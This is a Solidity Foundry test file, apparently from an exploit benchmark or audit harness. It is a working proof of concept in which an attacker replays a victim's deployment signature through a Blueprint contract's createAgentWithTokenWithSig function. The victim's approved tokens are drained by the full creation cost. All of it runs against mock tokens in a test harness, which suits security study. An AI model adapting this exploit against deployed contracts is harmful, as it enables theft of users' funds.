// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_366_L05_r1 is ExhibitHarness {
    uint256 private constant COST = 100_000e18;
    uint256 private constant VICTIM_BAL = 1_000_000e18;
    uint256 private constant PK = 0xA11CE;

    function exploit() internal override {
        address victim = vm.addr(PK);
        address attacker = address(0xBEEF);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _configurePayment();
        _fundAndApprove(victim);

        bytes32 pid = keccak256("exploit-project-L05");
        string memory proposal = "base64Proposal";
        string memory url = "https://app.crestal.network";
        bytes memory sig = _sign(pid, proposal, url);

        uint256 beforeBal = mockToken.balanceOf(victim);

        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(
            pid, proposal, address(0), url, address(mockToken), sig
        );

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, COST, "victim not drained by max cost");
    }

    function _configurePayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundAndApprove(address victim) private {
        mockToken.mint(victim, VICTIM_BAL);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _sign(bytes32 pid, string memory proposal, string memory url)
        private
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
